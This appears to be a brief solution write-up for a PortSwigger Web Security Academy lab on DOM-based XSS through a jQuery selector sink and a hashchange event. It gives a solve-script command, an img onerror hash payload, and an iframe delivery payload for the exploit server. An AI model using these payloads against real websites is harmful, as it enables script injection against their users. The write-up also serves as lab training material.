# DOM XSS in jQuery selector sink using a hashchange event

https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event

## Exploit

1. `python portswigger/labs/xss/dom-jquery-hashchange/solve.py <lab-url>` confirms the
   `<img src=1 onerror=print()>` hash payload fires `print()`.
2. On the exploit server, set the body to the iframe below and Deliver to victim:
   `<iframe src="https://<lab-id>.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>`
